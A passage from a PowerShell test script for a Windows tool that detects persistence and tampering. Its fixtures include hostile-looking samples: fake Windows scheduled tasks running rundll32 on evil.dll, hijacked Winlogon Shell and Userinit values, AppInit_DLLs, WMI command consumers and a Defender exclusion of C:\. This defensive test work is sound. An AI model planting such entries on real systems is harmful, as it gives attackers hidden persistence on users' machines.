        Same (& $level (& $hidden '\Microsoft\Windows\Autochk\Proxy' '%windir%\system32\rundll32.exe /d shell32.dll,PerformAutochkOperations')) ''
    }
    Test 'check: a task that only pretends to belong to Windows is pointed out' {
        [IO.File]::WriteAllText("$temp\evil.dll", 'x')
        Same (& $level (& $hidden '\Microsoft\Windows\Fake\A' "%windir%\system32\rundll32.exe $temp\evil.dll,Run")) 'high'
        Same (& $level (& $hidden '\Microsoft\Windows\Fake\B' '%windir%\system32\rundll32.exe shell32.dll,ShellExec_RunDLL C:\x\a.exe')) 'high'
        Same (& $level (& $hidden '\Microsoft\Windows\Fake\C' 'powershell.exe -File C:\x\a.ps1')) 'high'
        Same (& $level (& $hidden '\Microsoft\Windows\Fake\D' '%windir%\system32\notepad.exe C:\x\a.xml')) 'notice'
        Same (& $level (& $hidden '\Microsoft\Windows\Fake\E' '%windir%\system32\notepad.exe; C:\x\a.exe')) 'notice'
        Same (& $level (& $hidden '\Other\F' '%windir%\system32\notepad.exe')) 'notice'
    }
    Test 'check: the hidden task of a known updater is quiet only with the right signature' {
        $task = { param($n, $by) $script:Signers["C:\n\u$n.exe"] = [pscustomobject]@{ state = 'valid'; name = $by }; & $hidden '\GoogleSystem\GoogleUpdater\Task1' "C:\n\u$n.exe" }
        Same (& $level (& $task 1 'Google LLC')) ''; Same (& $level (& $task 2 'Fabrikam')) 'notice'
    }
    Test 'check: standard settings are quiet, changed ones are not' {
        $w = 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
        foreach ($c in @(@('Shell', 'explorer.exe', ''), @('Shell', 'explorer.exe, C:\x\a.exe', 'high'), @('Userinit', 'C:\Windows\system32\userinit.exe,', ''), @('Userinit', 'C:\Windows\system32\userinit.exe,C:\x\a.exe', 'high'),
            @('BootExecute', 'autocheck autochk *', ''), @('Notification Packages', 'scecli evil', 'high'), @('AppInit_DLLs', 'a.dll', 'high'))) { Same (& $level (New-Entry hijack "$w\$($c[0])" $c[0] @{ value = $c[1]; where = $w })) $c[2] }
        Same (& $level (New-Entry cert 'LocalMachine\x' 'Microsoft Root Certificate Authority' @{ thumbprint = '00112233445566778899AABBCCDDEEFF00112233' })) 'high'
        Same (& $level (New-Entry cert 'LocalMachine\y' 'Microsoft Root Certificate Authority 2011' @{ thumbprint = '8F43288AD272F3103B6FB1428485EA3014C0BCFE' })) ''
        Same (& $level (New-Entry wmi 'CommandLineEventConsumer\SCM Event Log Consumer' 'SCM Event Log Consumer' @{ kind = 'CommandLineEventConsumer'; command = 'a.exe' })) 'high'
        Same (& $level (New-Entry defender 'Path\C:\Games\x' 'C:\Games\x' @{ kind = 'path' })) 'notice'
        Same (& $level (New-Entry defender 'Path\C:\' 'C:\' @{ kind = 'path' })) 'high'
        Same (& $level (New-Entry defender 'realtime' 'Real-time protection is turned off' @{ kind = 'setting' })) 'high'
    }
    Test 'check: certificates are listed once, and many unknown ones share a line' {
        $cert = { param($store, $n) $t = '{0:X40}' -f $n; New-Entry cert "$store\$t" "Odd $n" @{ thumbprint = $t; store = $store } }
        Same (& $level @((& $cert 'LocalMachine' 1), (& $cert 'CurrentUser' 1))) 'high'
        $r = New-Check (Snap @(1..30 | ForEach-Object { & $cert 'LocalMachine' $_ }))
        Same @($r.findings).Count 1; Same $r.findings[0].name '30 entries'; Same $r.findings[0].level 'high'
    }
    $odd = { param($print, $command = 'C:\n\odd.exe') Snap @((New-Entry service 'Odd' 'Odd' @{ command = $command }), (New-Entry file 'c:\n\odd.exe' 'odd.exe' @{ command = 'c:\n\odd.exe'; fingerprint = $print })) }
    Test 'known: a marked thing stays quiet until its file, maker or command changes' {
        $Folder = "$temp\known"; $script:Signers['C:\n\odd.exe'] = [pscustomobject]@{ state = 'none'; name = '' }; $script:Signers['C:\n\two.exe'] = $script:Signers['C:\n\odd.exe']
        $r = New-Check (& $odd 'one'); Same (@(Get-Groups $r) | ForEach-Object key) 'notice'
        Set-Known $r.findings[0] $true
        $groups = @(Get-Groups (New-Check (& $odd 'one') $null (Import-Marks))); Same ($groups | ForEach-Object key) 'known'; Same $groups[0].findings.Count 1
        foreach ($changed in (& $odd 'two'), (& $odd 'one' 'C:\n\two.exe')) { $r = New-Check $changed $null (Import-Marks); Same $r.findings[0].familiar 'False'; True ($r.findings[0].note -match 'changed since') }
        # With a signature, an update by the same maker is fine. Another maker is not.
        $mark = { param($by, $print) $f = (New-Check (& $odd $print)).findings[0]; $f.publisher = $by; Get-Mark $f @{ 'c:\n\odd.exe' = $print } }
        Same (& $mark 'Contoso' 'one') (& $mark 'Contoso' 'two'); True ((& $mark 'Contoso' 'one') -ne (& $mark 'Fabrikam' 'one'))
        Set-Known $r.findings[0] $false; Same (Import-Marks).Count 0
    }
    Test 'known: a risky thing leaves the headline but not the result' {
        $r = New-Check (Snap @((New-Entry startup 'x' 'x' @{ command = 'C:\Users\Public\x.exe' }))); True ((Get-CheckIntro $r) -match '^1 thing')
        $f = $r.findings[0]; $r = New-Check (Snap @((New-Entry startup 'x' 'x' @{ command = 'C:\Users\Public\x.exe' }))) $null @{ 'startup|x' = [pscustomobject]@{ mark = $f.mark } }
        True ((Get-CheckIntro $r) -match '^Nothing here'); True ((ConvertTo-Report $r) -match 'You know these'); True ((ConvertTo-ShareText $r) -match 'temporary or shared folder')
    }
    Test 'known: the commands mark, list and forget by name' {
        $dir = "$temp\knowcmd"; [void][IO.Directory]::CreateDirectory($dir)
        $items = foreach ($n in 'Alpha One', 'Alpha Two') { New-Entry startup $n $n @{ command = "C:\Users\Public\$($n -replace ' ').exe" } }
        [IO.File]::WriteAllText("$dir\last-check.json", (ConvertTo-Json (Snap $items) -Depth 6))
        $run = { try { & $tool @args -Folder $dir 6>&1 | Out-String } catch { $_.Exception.Message } }
        True ((& $run know) -match 'not marked anything'); True ((& $run know nothing) -match 'pointed out nothing'); True ((& $run know alpha) -match 'Several names match')
        True ((& $run know two) -match 'Marked as known: Alpha Two'); True ((& $run know) -match 'Alpha Two \(since'); True ((& $run forget two) -match 'again: Alpha Two'); True ((& $run know) -match 'not marked anything')
        [IO.File]::WriteAllText("$dir\known.json", '{broken'); True ((& $run know two) -match 'Delete it to start a new one')
    }
    Test 'actions: each finding offers fitting places, and only real local files' {
        $of = { param($area, $id, $name, $detail, $change = 'added') Get-Actions (Add-Explanation ([pscustomobject]@{ change = $change; fields = @(); item = New-Entry $area $id $name $detail })) }
        Same ((& $of service 'n' 'Odd' @{ command = $notepad }) | ForEach-Object label) 'Open Services Show file Look it up online'
        Same (& $of service 'n' 'Odd' @{ command = $notepad })[1].arguments "/select,`"$notepad`""
        Same ((& $of startup 'n' 'Odd' @{ command = '\\server\share\a.exe' }) | ForEach-Object label) 'Open Startup apps Look it up online'
        Same ((& $of defender 'Path\C:\secret' 'C:\secret' @{ kind = 'path' }) | ForEach-Object label) 'Open Windows Security'
        Same ((& $of startup 'n' 'Odd' @{ command = $notepad } 'removed') | ForEach-Object label) 'Show file Look it up online'
        Same (& $of task 't' 't' @{ command = "powershell -File $PSScriptRoot\run.ps1" })[1].arguments "/select,`"$PSScriptRoot\run.ps1`""
        foreach ($area in $Areas.Keys) { [void]@(& $of $area 'x' 'x' @{ command = 'x' }) }
    }
    Test 'actions: a search holds no private details, random ids or web syntax' {
        $q = { param($name) Get-Search ([pscustomobject]@{ area = 'task'; name = $name; detail = [pscustomobject]@{} }) }
        Same (& $q 'Vendor\Update {8AA56631-6070-4A5B-9C3D-0123456789AB} S-1-5-21-1-2-3-1001') 'Update Windows'
        Same (& $q 'ab & cd?x=1#"y"') 'ab & cd x 1 y Windows'; Same (& $q '{8AA56631-6070-4A5B-9C3D-0123456789AB}') ''
        if ($env:USERNAME.Length -ge 3 -and $CommonNames -notcontains $env:USERNAME) { Same (& $q "Sync $env:USERNAME") 'Sync Windows' }
    }
    $manifest = '<Package xmlns="p" xmlns:u="u"><Properties><DisplayName>ms-resource:Name</DisplayName><PublisherDisplayName>Contoso</PublisherDisplayName>{0}</Properties><Extensions>' +
        '<u:Extension Category="windows.startupTask"><u:StartupTask TaskId="On" Enabled="false" DisplayName="Contoso Helper" /></u:Extension><u:Extension Category="windows.startupTask"><u:StartupTask TaskId="Off" Enabled="true" DisplayName="x" /></u:Extension>' +
        '<u:Extension Category="windows.startupTask"><u:StartupTask TaskId="Default" Enabled="true" DisplayName="ms-resource:y" /></u:Extension><u:Extension Category="windows.fileExplorerContextMenus"><u:M><u:ItemType Type="*"><u:Verb Id="a" Clsid="AB" /></u:ItemType><u:ItemType Type="Directory"><u:Verb Id="b" Clsid="{ab}" /></u:ItemType></u:M></u:Extension></Extensions>' +
        '<Capabilities><u:Capability Name="runFullTrust" /></Capabilities></Package>'
    Test 'apps: finds what a package starts and adds to menus' {
        $items = @(ConvertFrom-AppManifest 'Contoso.Tool_abc' '' 'Microsoft Store' '' ($manifest.Replace('{0}', '')) @{ On = 2; Off = 1 })
        Same (($items | ForEach-Object { "$($_.area):$($_.name)" }) -join '|') 'app:Contoso.Tool|startup:Contoso Helper|startup:Contoso.Tool|explorer:Contoso.Tool'
        Same $items[3].detail.where 'directory, files (menu)'; Same $items[0].detail.maker 'Contoso'; True ($items[0].detail.access -like 'full*')
        Same @(ConvertFrom-AppManifest 'F_abc' '' '' '' ($manifest.Replace('{0}', '<Framework>true</Framework>')) @{}).Count 0
    }
    Test 'apps: a package that belongs to an ordinary program keeps its files elsewhere' {
        foreach ($d in 'program', 'store\P_1_x64__abc') { [void][IO.Directory]::CreateDirectory("$temp\$d") }
        [IO.File]::WriteAllText("$temp\store\P_1_x64__abc\AppxManifest.xml", 'x')
        Same (Find-PackageFile "$temp\program" 'P_1_x64__abc' 'AppxManifest.xml' "$temp\store") "$temp\store\P_1_x64__abc\AppxManifest.xml"
        [IO.File]::WriteAllText("$temp\program\AppxManifest.xml", 'x'); Same (Find-PackageFile "$temp\program" 'P_1_x64__abc' 'AppxManifest.xml' "$temp\store") "$temp\program\AppxManifest.xml"
        Same (Find-PackageFile "$temp\program" 'Q' 'none' "$temp\store") ''
    }
    Test 'link: the processor type in a name does not matter' {
        $r = New-Result (Snap @()) (Snap @((New-Entry program 'p' 'Notepad++ (ARM 64-bit)' @{ version = '8' }), (New-Entry app 'app\NotepadPlusPlus_x' 'Notepad++' @{ package = 'NotepadPlusPlus_x'; source = 'Microsoft Store' })))
        True (@($r.findings | Where-Object area -eq 'app')[0].link) 'no link'
    }
    Test 'apps: an older snapshot without them does not make everything look new' {
        $items = @(ConvertFrom-AppManifest 'Contoso.Tool_abc' '' 'Microsoft Store' '' ($manifest.Replace('{0}', '')) @{})
        $old = Snap @(); $old.areas = @($old.areas | Where-Object { $_ -ne 'app' })
        $r = New-Result $old (Snap $items); Same $r.findings.Count 0; True ($r.warnings -match 'App package')
        Same @((New-Result (Snap @()) (Snap $items)).findings).Count 4
    }
    Test 'apps: a missing signature is worth knowing, a normal one is counted' {
        Same (& $level (New-Entry app 'app\a' 'a' @{ source = 'no signature found'; maker = '' })) 'notice'; Same (& $level (New-Entry app 'app\a' 'a' @{ source = 'Microsoft Store'; maker = 'A' })) ''
    }
    Test 'check: shows what is new since the last one, once' {
        $a = New-Entry startup 'a' 'Old' @{ command = $notepad }; $b = New-Entry startup 'b' 'Fresh' @{ command = $notepad }; $c = New-Entry program 'c' 'Gone' @{ version = '1' }
        $b.detail.command = 'C:\x\fresh.exe'; $r = New-Check (Snap @($a, $b)) (Snap @($a, $c))
        Same (($r.findings | ForEach-Object { "$($_.name)=$($_.status)" }) -join '; ') 'Fresh=new since the last check; Gone=gone since the last check; 1 entry=on this PC'
        Same ((Get-Groups $r | ForEach-Object title) -join '; ') 'Since the last check; Everything else'
        True ((Get-CheckIntro $r) -match 'Compared with the last check'); True ((Get-CheckIntro (New-Check (Snap $a))) -match 'This was the first check')
    }
    Test 'check: long lists are counted, readable in the report, and left out of the copy for sharing' {
        $r = New-Check (Snap @(1..5 | ForEach-Object { New-Entry program "p$_" "Secret hobby $_" @{ version = '1' } }))
        True ((ConvertTo-Report $r) -match 'Secret hobby 3'); $text = ConvertTo-ShareText $r
        True ($text -match '5 entries' -and $text -notmatch 'Secret hobby')
    }
    Test 'signers: many at once give the same answer as one by one' {
        $files = @(Get-ChildItem "$env:SystemRoot\System32\*.exe" | Select-Object -First 12 -ExpandProperty FullName) + $tool
        foreach ($f in $files) { $script:Signers.Remove($f) }; Read-Signers $files
        foreach ($f in $files) { $one = & $ReadSignature $f; Same "$($script:Signers[$f].state) $($script:Signers[$f].name)" "$($one.state) $($one.name)" }
    }
    Test 'this PC: a check works, and a second one compares' {
        $r = & $tool check -Folder "$temp\check" -Json | Out-String | ConvertFrom-Json
        Same $r.mode 'check'; Same $r.before ''
        foreach ($f in $r.findings | Where-Object level -eq 'high') { Write-Host "      look closely: $($f.label) | $($f.name -replace [regex]::Escape($env:USERNAME), '[user]') | $($f.clues -join ' ')" }
        True (@($r.findings | Where-Object change -eq 'list').Count -ge 6); True (@($r.findings | Where-Object { $_.change -ne 'list' }).Count -lt 60) 'too many single findings on an ordinary PC'
        True (Test-Path "$temp\check\last-check.json")
        $snapshot = Import-Snapshot "$temp\check\last-check.json"; True (@((New-Check $snapshot $snapshot).findings | Where-Object { $_.status -like '*since*' }).Count -eq 0)
        [IO.File]::WriteAllText("$temp\check\last-check.json", 'broken')
    }
    Test 'watch: refuses missing and unsuitable files before doing anything' {
        [IO.File]::WriteAllText("$temp\notes.txt", 'x')
        foreach ($c in @('', 'Name the installer'), @("$temp\none.exe", 'There is no file'), @("$temp\notes.txt", 'can start .exe')) {
            $out = & $tool watch $c[0] -Folder "$temp\w" -NoPrompt 6>&1 | Out-String
            True ($out -match $c[1]) $out
        }
        True (-not (Test-Path "$temp\w")) 'a snapshot was saved'
    }
    Test 'watch: runs an installer with an awkward name and compares' {
        $dir = "$temp\My Apps & [1]"
        [void][IO.Directory]::CreateDirectory($dir)
        $change = if ($Live) { "reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v ResidueWatch /d notepad.exe /f`r`n" } else { '' }
        [IO.File]::WriteAllText("$dir\it's a setup.cmd", "@echo off`r`n>ran.txt echo %1`r`n$change")
        try { $r = & $tool watch "$dir\it's a setup.cmd" /quiet -Folder "$temp\w" -Json | Out-String | ConvertFrom-Json }
        finally { if ($Live) { Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' ResidueWatch -ErrorAction SilentlyContinue } }
        Same ([IO.File]::ReadAllText("$dir\ran.txt").Trim()) '/quiet'
        Same $r.format 'residue-result-1'
        Same $r.program "it's a setup.cmd"
        Same @(Get-ChildItem "$temp\w" -Filter 'it-s-a-setup-*-before.json').Count 1
        if ($Live) { True (@($r.findings | Where-Object { $_.change -eq 'added' -and $_.name -eq 'ResidueWatch' }).Count) 'change not found' }
    }
    Test 'start: the documented command works with the default Windows script setting' {
        # Without ".cmd", PowerShell picks residue.ps1, which Windows blocks for most people.
        foreach ($file in 'README.md', 'residue.ps1') {
            True (-not ([IO.File]::ReadAllText("$PSScriptRoot\..\$file") -match '\.\\residue (watch|check|know|forget|before|after|leftovers|share|show|compare)')) "$file leaves out .cmd"
        }
        $root = (Resolve-Path "$PSScriptRoot\..").Path.Replace("'", "''")
        $out = & "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Restricted -Command "Set-Location -LiteralPath '$root'; .\residue.cmd help" | Out-String
        True ($out -match 'residue\.cmd watch FILE') $out
    }
    if ($Live) {
        Test 'live: real changes are found' {
            $run = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; $hosts = "$env:SystemRoot\System32\drivers\etc\hosts"; $saved = [IO.File]::ReadAllBytes($hosts)
            & $tool before -Folder $temp -Name live 6>$null
            try {
                # A brand-new Windows account has no Run key yet.
                if (-not (Test-Path $run)) { [void](New-Item $run) }
                Set-ItemProperty $run 'ResidueTest' 'cmd /c echo https://example.com'
                [void](schtasks /create /f /tn ResidueTest /sc onlogon /tr notepad.exe)
                Add-Content $hosts "`r`n127.0.0.1 residue.example"
                $r = & $tool after -Folder $temp -Name live -Json | Out-String | ConvertFrom-Json
            } finally {
                Remove-ItemProperty $run 'ResidueTest' -ErrorAction SilentlyContinue
                [void](schtasks /delete /f /tn ResidueTest)
                [IO.File]::WriteAllBytes($hosts, $saved)
            }
            $found = @($r.findings | Where-Object change -eq 'added' | ForEach-Object { "$($_.area):$($_.name)" })
            foreach ($wanted in 'startup:ResidueTest', 'task:ResidueTest', 'hosts:residue.example') { True ($found -contains $wanted) "missing $wanted in $($found -join ', ')" }
        }
    }
} finally { Remove-Item -LiteralPath $temp -Recurse -Force }

if ($script:Failures) { Write-Host "$script:Failures failed" -ForegroundColor Red; exit 1 }
Write-Host 'All tests passed' -ForegroundColor Green
